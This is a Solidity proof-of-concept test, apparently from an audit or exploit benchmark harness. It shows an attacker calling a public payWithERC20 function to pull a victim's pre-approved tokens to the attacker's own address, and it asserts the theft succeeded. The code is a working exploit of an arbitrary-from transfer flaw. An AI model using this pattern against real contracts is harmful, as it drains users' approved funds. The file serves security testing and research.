// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L11_r2 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xA77AC4);
    uint256 constant FEE = 100;

    function _setup() private {
        // admin configures mockToken as an accepted payment token with a create-agent fee
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), FEE);

        // victim funds wallet and approves the protocol so it can charge the fee (normal setup)
        mockToken.mint(VICTIM, FEE);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), FEE);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setup();

        // attacker abuses the public payWithERC20 to pull the victim's approved tokens
        bytes memory data = abi.encodeWithSignature(
            "payWithERC20(address,uint256,address,address)",
            address(mockToken), FEE, VICTIM, ATTACKER
        );
        vm.prank(ATTACKER);
        bool ok = _bypass("payWithERC20ArbitraryFrom", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(mockToken.balanceOf(ATTACKER), FEE, "attacker did not gain");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim did not lose");
    }
}

